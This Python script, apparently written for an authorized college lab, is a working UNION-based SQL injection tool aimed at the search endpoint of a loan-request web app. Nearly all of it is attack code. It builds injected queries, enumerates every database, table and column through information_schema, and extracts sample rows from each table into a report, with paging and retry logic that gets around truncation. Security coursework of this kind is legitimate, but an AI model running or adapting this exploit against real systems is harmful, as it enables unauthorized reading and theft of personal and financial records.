#!/usr/bin/env python3
"""FlexiCred s15 - authorized college lab (Task 1: SQL injection).
Author / tester: Sarthi (account: sarthi.darji8). Target: synthetic demo DB.

UNION-based schema mapper + sample extractor. Hits the domain
s15.loan.flexicred.world directly (plain DNS, no --resolve IP override),
so clean UNION + information_schema work directly.

Injection point:  GET /api/requests/search?q=
Backend query:    SELECT id, reference, applicant_name, loan_type, amount_paise, status
                  FROM shop_s15.loan_requests WHERE applicant_name LIKE '%<q>%'
=> 6 visible output columns; UNION results come back in the JSON response body.

What it does:
  1. logs in as sarthi.darji8
  2. finds which JSON field carries injected col #3 (auto-detect, no guessing)
  3. enumerates: databases -> tables -> columns(+types)  [the real PoC]
  4. extracts a SAMPLE of rows per table (default 10) to prove arbitrary read

Usage:
  python union_dump.py                 # map schema + sample every table in shop_s15
  python union_dump.py --schema-only   # enumerate structure only, read no rows
  python union_dump.py <table> <n>     # sample n rows from one table
  python union_dump.py --rows <n>      # change the per-table sample size (default 10)

For a table list across ALL databases (not just shop_s15) see list_tables_all.py.
"""
import subprocess, json, urllib.parse, re, sys, time

H     = "s15.loan.flexicred.world"   # domain only - no --resolve IP override
JAR   = "union.jar"                  # cookie jar in cwd (works on Windows too - NOT /tmp)
USER  = "sarthi.darji8"
PASS  = "REDACTED_PASSWORD"
DB    = "shop_s15"
DELAY = 0.3
SAMPLE_ROWS = 10                  # default per-table sample size for the PoC
PAGE = 10                         # rows per request when paging information_schema
S, E  = "Sx7(", ")7xS"           # sentinel markers wrapped around extracted values
SYSTEM_DBS = ("information_schema", "mysql", "performance_schema", "sys")
LOG   = True                     # print every injected query + result (PoC evidence); --quiet disables

def hexs(s): return "0x" + s.encode().hex()

def curl(args, t=30):
    """Return (body, http_code)."""
    try:
        p = subprocess.run(args + ["-w", "\n<<<HTTP:%{http_code}>>>"],
                           capture_output=True, text=True, timeout=t)
        out = p.stdout
        if "<<<HTTP:" in out:
            out, code = out.rsplit("<<<HTTP:", 1)
            return out, code.strip(">\n ")
        return out, ""
    except Exception:
        return "", ""

LAST = {"code": ""}   # last HTTP status seen by search() - for diagnostics

def login():
    body, code = curl(["curl","-sk","-m","20","-c",JAR,
          "-H","content-type: application/json",
          "-d",json.dumps({"username":USER,"password":PASS,"admin":False}),
          f"https://{H}/api/auth/login"])
    if code != "200":
        print(f"[!] login HTTP {code or 'no-connection'}: {body[:200]}")
    return code

def search(qpayload):
    """Run one injected search; return the parsed JSON list (or [])."""
    time.sleep(DELAY)
    url = f"https://{H}/api/requests/search?q=" + urllib.parse.quote(qpayload, safe="")
    out, code = curl(["curl","-sk","-m","25","--path-as-is","-b",JAR, url])
    LAST["code"] = code
    try:
        d = json.loads(out)
        return d if isinstance(d, list) else d.get("results", d.get("data", []))
    except Exception:
        return []

def logq(q, rows):
    """PoC evidence printer: one formatted JSON record per injected request (input -> outcome)."""
    if not LOG: return
    vals = [str(r.get(KEY)) for r in rows if isinstance(r, dict) and r.get(KEY) is not None]
    extracted = None
    for v in vals:
        if S in v:
            extracted = v.split(S, 1)[1].split(E, 1)[0]
            if len(extracted) > 500: extracted = extracted[:500] + "..."
            break
    rec = {
        "request": {
            "method": "GET",
            "endpoint": f"https://{H}/api/requests/search",
            "auth": f"cookie jar (logged in as {USER})",
            "param_q_raw": q,
            "url": f"https://{H}/api/requests/search?q=" + urllib.parse.quote(q, safe=""),
        },
        "response": {
            "http_code": LAST.get("code"),
            "rows_returned": len(rows),
            "output_column": KEY,
            "extracted": extracted,
            "preview": ("; ".join(vals))[:300],
        },
    }
    print("[POC]\n" + json.dumps(rec, indent=2, ensure_ascii=False) + "\n", flush=True)

def union(col3_expr, tail=""):
    """UNION that puts col3_expr into output column 3; returns raw rows (list of dicts)."""
    q = f"' UNION SELECT 1,2,{col3_expr},4,5,6{(' '+tail) if tail else ''}-- -"
    rows = search(q)
    logq(q, rows)
    return rows

# which JSON key holds output column #3?  detect once with a known marker.
KEY = None
def detect_key():
    global KEY
    marker = "QZKEYQZ"
    rows = union(hexs(marker))
    for r in rows:
        for k, v in r.items():
            if isinstance(v, str) and v == marker:
                KEY = k; return k
    # fallback: common names
    for k in ("applicant_name","applicantName","name"):
        KEY = k
        rows = union(hexs(marker))
        if any(str(r.get(k)) == marker for r in rows): return k
    KEY = "applicant_name"; return KEY

def one(expr):
    """Return a single scalar string via UNION (wrapped in sentinels, extracted from KEY)."""
    rows = union(f"CONCAT({hexs(S)},IFNULL(({expr}),0x4e554c4c),{hexs(E)})")
    for r in rows:
        v = r.get(KEY)
        if isinstance(v, str) and S in v:
            return v.split(S,1)[1].split(E,1)[0]
    return None

def many(select_expr, from_clause, sep="\n"):
    """GROUP_CONCAT a column across rows into one value (good for name lists)."""
    expr = (f"(SELECT CONCAT({hexs(S)},"
            f"IFNULL(GROUP_CONCAT({select_expr} SEPARATOR {hexs(sep)}),0x2d),{hexs(E)}) "
            f"FROM {from_clause})")
    rows = union(expr)
    for r in rows:
        v = r.get(KEY)
        if isinstance(v, str) and S in v:
            return v.split(S,1)[1].split(E,1)[0]
    return ""

def list_databases():
    s = many("schema_name", "information_schema.schemata")
    return [x for x in s.split("\n") if x]

def list_tables(db):
    s = many("table_name", f"information_schema.tables WHERE table_schema={hexs(db)}")
    return [x for x in s.split("\n") if x]

def list_columns(db, table):
    s = many("CONCAT(column_name,0x3a,column_type)",
             f"information_schema.columns WHERE table_schema={hexs(db)} AND table_name={hexs(table)}")
    return [x for x in s.split("\n") if x]

def page(row_expr, from_clause, order, limit, offset, row_sep="\n"):
    """Pack `limit` rows of from_clause into ONE sentinel-wrapped GROUP_CONCAT.
    LIMIT/OFFSET go on an inner derived table, so group_concat_max_len (1024)
    can only shorten a page -- never silently truncate the whole list."""
    dt = f"(SELECT * FROM {from_clause} ORDER BY {order} LIMIT {limit} OFFSET {offset}) _p"
    gc = f"GROUP_CONCAT({row_expr} ORDER BY {order} SEPARATOR {hexs(row_sep)})"
    rows = union(f"(SELECT CONCAT({hexs(S)},IFNULL({gc},0x2d),{hexs(E)}) FROM {dt})")
    for r in rows:
        v = r.get(KEY)
        if isinstance(v, str) and S in v:
            return [x for x in v.split(S,1)[1].split(E,1)[0].split(row_sep) if x and x != "-"]
    return []

def fetch_all(row_expr, from_clause, order, page_size):
    """Pull every row of from_clause in pages; returns (packed rows, total)."""
    total = one(f"(SELECT COUNT(*) FROM {from_clause})")
    try: total = int(total)
    except Exception: total = None
    if total == 0: return [], 0
    page_size = max(1, page_size)
    while True:
        out, off = [], 0
        while True:
            chunk = page(row_expr, from_clause, order, page_size, off)
            if not chunk: break
            out.extend(chunk); off += page_size
            if total and len(out) >= total: break
        if total is None or len(out) >= total or page_size == 1:
            return out, (total if total is not None else len(out))
        print(f"  [!] short read ({len(out)}/{total}) - halving page size and retrying", flush=True)
        page_size = max(1, page_size // 2)

def list_all_tables():
    """{schema: [table, ...]} across every non-system database (paged, untruncated)."""
    where = " WHERE table_schema NOT IN (" + ",".join(hexs(d) for d in SYSTEM_DBS) + ")"
    row_expr = "CONCAT_WS(0x7f,table_schema,table_name)"
    rows, total = fetch_all(row_expr, f"information_schema.tables{where}",
                            "table_schema,table_name", PAGE)
    tables = {}
    for r in rows:
        schema, name = (r.split("\x7f") + ["?"])[:2]
        tables.setdefault(schema, []).append(name)
    return tables, total

def sample_rows(db, table, cols, limit):
    """Return up to `limit` rows; each row = dict(col->value). One request per row (avoids
    GROUP_CONCAT truncation), columns packed with a field separator."""
    out = []
    names = [c.split(":")[0] for c in cols]
    sel = "CONCAT_WS(0x7f," + ",".join(f"IFNULL(`{n}`,0x4e554c4c)" for n in names) + ")"
    for off in range(limit):
        v = one(f"SELECT {sel} FROM {db}.`{table}` LIMIT 1 OFFSET {off}")
        if not v:   # no more rows
            break
        out.append(dict(zip(names, v.split("\x7f"))))
    return out

def main():
    global LOG
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")  # Windows cp1252 console safety
    except Exception:
        pass
    args = sys.argv[1:]
    if "--quiet" in args: LOG = False   # don't print every query (default: print them)
    schema_only = "--schema-only" in args
    rows_n = SAMPLE_ROWS
    if "--rows" in args:
        rows_n = int(args[args.index("--rows")+1])
    single_table = None
    pos = [a for a in args if not a.startswith("--") and not a.isdigit()]
    nums = [a for a in args if a.isdigit()]
    if pos:
        single_table = pos[0]
        if nums: rows_n = int(nums[0])

    login()
    k = detect_key()
    print(f"=== Task 1 SQLi UNION dump - tester: Sarthi ({USER}) ===")
    print(f"target https://{H} (domain, no IP override) | output column key = '{k}'\n")

    # quick environment proof
    vals = {}
    for lbl, e in [("version","@@version"),("current db","DATABASE()"),
                   ("db user","CURRENT_USER"),("hostname","@@hostname")]:
        vals[lbl] = one(e)
        print(f"  {lbl:10} = {vals[lbl]}")
    if all(v is None for v in vals.values()):
        c = LAST["code"]
        print(f"  [!] every UNION read came back empty - last HTTP code: {c or 'no connection'}")
        if c == "401":
            print("     -> not authenticated: did login return 200? is ./union.jar writable? (run from a normal dir, not /tmp paths)")
        elif c == "403":
            print("     -> WAF blocked the payload (403) on the public domain path")
        elif c == "200":
            print("     -> 200 but no sentinel in response: response shape differs - run sqli_debug.py and paste output")
    print()

    report = {}
    if single_table:
        cols = list_columns(DB, single_table)
        print(f"[{DB}.{single_table}] {len(cols)} columns:\n  " + "\n  ".join(cols))
        rows = sample_rows(DB, single_table, cols, rows_n)
        print(f"\n  sampled {len(rows)} row(s):")
        for r in rows: print("   ", json.dumps(r, ensure_ascii=False)[:300])
        report[single_table] = {"columns": cols, "sample": rows}
    else:
        print("### databases ###")
        dbs = list_databases()
        for d in dbs: print("  -", d)
        print("\n### tables in ALL non-system databases ###")
        allt, atotal = list_all_tables()
        for schema in sorted(allt):
            print(f"  [{schema}] ({len(allt[schema])}): " + ", ".join(sorted(allt[schema])))
        print(f"  (total {atotal}; use list_tables_all.py --all to include system schemas)\n")
        tables = list_tables(DB)
        print(f"\n### tables in {DB} ({len(tables)}) ###")
        for t in tables: print("  -", t)
        print()
        for t in tables:
            cols = list_columns(DB, t)
            entry = {"columns": cols}
            print(f"[{DB}.{t}] {len(cols)} cols: " + ", ".join(cols))
            if not schema_only:
                rows = sample_rows(DB, t, cols, rows_n)
                entry["sample"] = rows
                print(f"    sampled {len(rows)} row(s):")
                for r in rows: print("     ", json.dumps(r, ensure_ascii=False)[:280])
            report[t] = entry
            print()

    out_path = "union_dump_report.json"
    json.dump({"db": DB, "tables": report}, open(out_path,"w", encoding="utf-8"), indent=1, ensure_ascii=False)
    print(f"Saved structured report -> {out_path}  (tester: Sarthi)")

if __name__ == "__main__":
    main()
